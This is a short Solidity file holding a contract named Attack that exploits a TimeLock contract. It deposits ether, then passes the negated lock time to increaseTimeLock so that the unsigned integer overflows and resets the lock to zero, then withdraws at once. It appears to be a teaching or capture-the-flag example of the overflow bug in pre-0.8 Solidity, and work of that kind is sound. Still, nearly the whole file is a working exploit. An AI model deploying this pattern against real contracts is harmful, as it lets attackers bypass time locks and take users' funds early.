//SPDX-License-Identifier: MIT
pragma solidity ^0.6.10;

interface ITimeLock {
    function increaseTimeLock(uint _secondsToIncrease) external;

    function lockTime(address) external view returns (uint256);

    function deposit() external payable;

    function withdraw() external;
}

contract Attack {
    ITimeLock public timeLock;

    constructor(address _timeLockAddress) public {
        timeLock = ITimeLock(_timeLockAddress);
    }

    function attack() external payable {
        timeLock.deposit{value: msg.value}();
        timeLock.increaseTimeLock(uint(-timeLock.lockTime(address(this))));
        timeLock.withdraw();
    }

    fallback() external payable {}
}
